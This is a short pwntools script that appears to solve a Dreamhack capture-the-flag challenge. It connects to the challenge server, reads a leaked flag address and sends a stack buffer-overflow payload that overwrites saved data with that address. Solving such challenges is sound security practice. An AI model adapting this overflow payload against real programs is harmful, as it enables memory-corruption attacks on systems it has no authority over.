from pwn import *

p = remote("host3.dreamhack.games", 10356)

p.recvuntil(b"real flag address (mmapped address): ")
real_flag_addr = int(p.recvline().strip(), 16)

p.recvuntil(b"input: ")

payload = b"A" * 0x20
payload += b"B" * 8
payload += p64(real_flag_addr)
payload += p64(real_flag_addr)
payload += p32(0)

p.send(payload)

p.interactive()